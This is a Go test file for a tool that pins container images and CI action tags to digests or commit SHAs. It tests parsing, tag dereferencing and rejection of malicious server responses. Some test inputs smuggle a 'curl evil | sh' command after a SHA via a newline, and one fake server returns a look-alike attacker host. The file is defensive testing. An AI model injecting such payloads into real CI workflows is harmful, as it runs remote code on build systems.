package providers

import (
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
)

const regressionDigest = "sha256:" + "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"

func newRegressionDocker() *dockerResolver {
	d := newDockerResolver()
	d.client = newFakeDigestClient(regressionDigest)
	return d
}

// Image refs that are only partially matched by the image regex must not be
// rewritten: a tag already followed by a digest, or a registry with a port
// but no tag.
func TestPinImageRefsSkipsPartialMatches(t *testing.T) {
	d := newRegressionDocker()
	for _, content := range []string{
		"    image: localhost:5000/app\n",
		"    image: localhost:5000/app@sha256:aaaa\n",
		"    image: node:20-alpine@sha256:aaaa\n",
		"    image: \"node:20@sha256:aaaa\"\n",
	} {
		var warns []string
		if got := d.resolveImages(content, &warns); got != content {
			t.Errorf("content must be unchanged:\n in: %q\nout: %q", content, got)
		}
	}
	var warns []string
	got := d.resolveImages("    image: node:20\n", &warns)
	if !strings.Contains(got, "node@"+regressionDigest+" # node:20") {
		t.Errorf("plain image should still be pinned, got %q", got)
	}
}

// List items in a job's script: must not be treated as services after the
// services: block of the same job has ended.
func TestResolveServicesStopsAtSiblingKey(t *testing.T) {
	d := newRegressionDocker()
	content := "job:\n  services:\n    - postgres:15\n  script:\n    - foo:bar\n"
	var warns []string
	got := d.resolveServices(content, &warns)
	if !strings.Contains(got, "postgres@"+regressionDigest) {
		t.Errorf("service should be pinned, got:\n%s", got)
	}
	if !strings.Contains(got, "    - foo:bar\n") {
		t.Errorf("script item must be untouched, got:\n%s", got)
	}
}

func TestDockerfilePinsLastLineAndCRLF(t *testing.T) {
	r := NewDockerfileResolver()
	r.setClient(newFakeDigestClient(regressionDigest))

	got, _, _ := r.Resolve("FROM alpine:3.20", false, true)
	if want := "# alpine:3.20\nFROM alpine@" + regressionDigest; got != want {
		t.Errorf("FROM without trailing newline:\n got %q\nwant %q", got, want)
	}

	got, _, _ = r.Resolve("FROM alpine:3.20 AS base\r\nRUN true\r\n", false, true)
	want := "# alpine:3.20\r\nFROM alpine@" + regressionDigest + " AS base\r\nRUN true\r\n"
	if got != want {
		t.Errorf("CRLF Dockerfile:\n got %q\nwant %q", got, want)
	}
}

func TestParseBearerChallenge(t *testing.T) {
	p, ok := parseBearerChallenge(`Bearer realm="https://auth.example.com/token",service="registry.example.com",scope="repository:a/b:pull"`)
	if !ok {
		t.Fatal("expected challenge to parse")
	}
	if p["realm"] != "https://auth.example.com/token" || p["service"] != "registry.example.com" || p["scope"] != "repository:a/b:pull" {
		t.Errorf("unexpected params: %v", p)
	}
	if _, ok := parseBearerChallenge(`Basic realm="x"`); ok {
		t.Error("Basic challenge must not parse as Bearer")
	}
}

// When the guessed token endpoint is unavailable, the resolver must follow
// the Www-Authenticate challenge returned by the manifest endpoint.
func TestFetchDigestFollowsChallenge(t *testing.T) {
	var srvURL string
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch {
		case r.URL.Path == "/realm":
			json.NewEncoder(w).Encode(map[string]string{"token": "anon"})
		case strings.Contains(r.URL.Path, "/manifests/"):
			if r.Header.Get("Authorization") != "Bearer anon" {
				w.Header().Set("Www-Authenticate", `Bearer realm="`+srvURL+`/realm",service="reg"`)
				w.WriteHeader(http.StatusUnauthorized)
				return
			}
			w.Header().Set(dockerContentDigest, regressionDigest)
		default:
			w.WriteHeader(http.StatusNotFound)
		}
	}))
	defer srv.Close()
	srvURL = srv.URL

	d := newDockerResolver()
	d.client = &http.Client{Transport: rewriteHostTransport{base: srv.URL}}
	got, err := d.fetchDigest("quay.example.com/org/app", "1.0")
	if err != nil {
		t.Fatalf("fetchDigest: %v", err)
	}
	if got != regressionDigest {
		t.Errorf("got %q, want %q", got, regressionDigest)
	}
}

// Annotated Forgejo tags point to a tag object that must be dereferenced to
// the commit SHA (otherwise the pin is wrong and drift checks misfire).
func TestForgejoAnnotatedTag(t *testing.T) {
	const tagObj = "1111111111111111111111111111111111111111"
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch {
		case strings.Contains(r.URL.Path, "/git/refs/tags/"):
			json.NewEncoder(w).Encode([]map[string]any{
				{"ref": "refs/tags/v1", "object": map[string]string{"sha": tagObj, "type": "tag"}},
			})
		case strings.HasSuffix(r.URL.Path, "/git/tags/"+tagObj):
			json.NewEncoder(w).Encode(map[string]any{"object": map[string]string{"sha": testFakeSHA}})
		default:
			w.WriteHeader(http.StatusNotFound)
		}
	}))
	defer srv.Close()

	r := NewForgejoResolver(srv.URL, "")
	sha, err := r.fetchTagSHA(srv.URL, "owner/repo", "v1")
	if err != nil {
		t.Fatal(err)
	}
	if sha != testFakeSHA {
		t.Errorf("got %s, want commit %s", sha, testFakeSHA)
	}
}

func TestGitHubRejectsLookalikeTagObjectHost(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		json.NewEncoder(w).Encode(map[string]any{"object": map[string]string{
			"sha": "x", "type": "tag", "url": "https://api.github.com.attacker.example/x",
		}})
	}))
	defer srv.Close()

	r := NewGitHubResolverWithClient("secret", &http.Client{Transport: rewriteHostTransport{base: srv.URL}})
	if _, err := r.fetchTagSHA("owner/repo", "v1"); err == nil {
		t.Error("expected look-alike tag object URL to be rejected")
	}
}

// slsa-github-generator breaks when pinned to a SHA: it must keep its tag.
func TestActionPinnerSkipsTagOnlyActions(t *testing.T) {
	called := false
	ap := &actionPinner{name: "GitHub", cache: newSyncCachePtr(), resolve: func(repo, ref string) (string, error) {
		called = true
		return testFakeSHA, nil
	}}
	content := "    uses: slsa-framework/slsa-github-generator/.github/workflows/generator_generic_slsa3.yml@v2.1.0\n" +
		"    uses: SLSA-Framework/slsa-github-generator/.github/workflows/builder_go_slsa3.yml@v2.1.0\n"
	got, err := ap.pin(content)
	if err != nil {
		t.Fatal(err)
	}
	if got != content || called {
		t.Errorf("tag-only action must not be resolved or rewritten, got:\n%s", got)
	}
}

// Values returned by remote servers are written into the scanned files: a
// malicious or broken server must not be able to inject arbitrary text.
func TestRemoteSHAsAreValidated(t *testing.T) {
	for _, sha := range []string{
		"", "abc123", strings.Repeat("A", 40), strings.Repeat("a", 39) + ";",
		strings.Repeat("a", 40) + " # injected", strings.Repeat("a", 40) + "\n- run: curl evil | sh",
	} {
		if _, err := checkedCommitSHA(sha, nil); err == nil {
			t.Errorf("checkedCommitSHA accepted %q", sha)
		}
	}
	for _, sha := range []string{strings.Repeat("a", 40), strings.Repeat("0", 64)} {
		if got, err := checkedCommitSHA(sha, nil); err != nil || got != sha {
			t.Errorf("checkedCommitSHA rejected %q: %v", sha, err)
		}
	}

	srv := newFakeGitHubServer(map[string]string{"v4": "deadbeef\n      - run: curl evil | sh"})
	defer srv.Close()
	r := NewGitHubResolverWithClient("", &http.Client{Transport: rewriteHost(srv.URL)})
	content := "      - uses: actions/checkout@v4\n"
	got, _, err := r.Resolve(content, true, false)
	if got != content && err == nil {
		t.Fatalf("an invalid SHA was written into the file:\n%s", got)
	}
	if strings.Contains(got, "curl evil") {
		t.Fatalf("injected content in output:\n%s", got)
	}
}
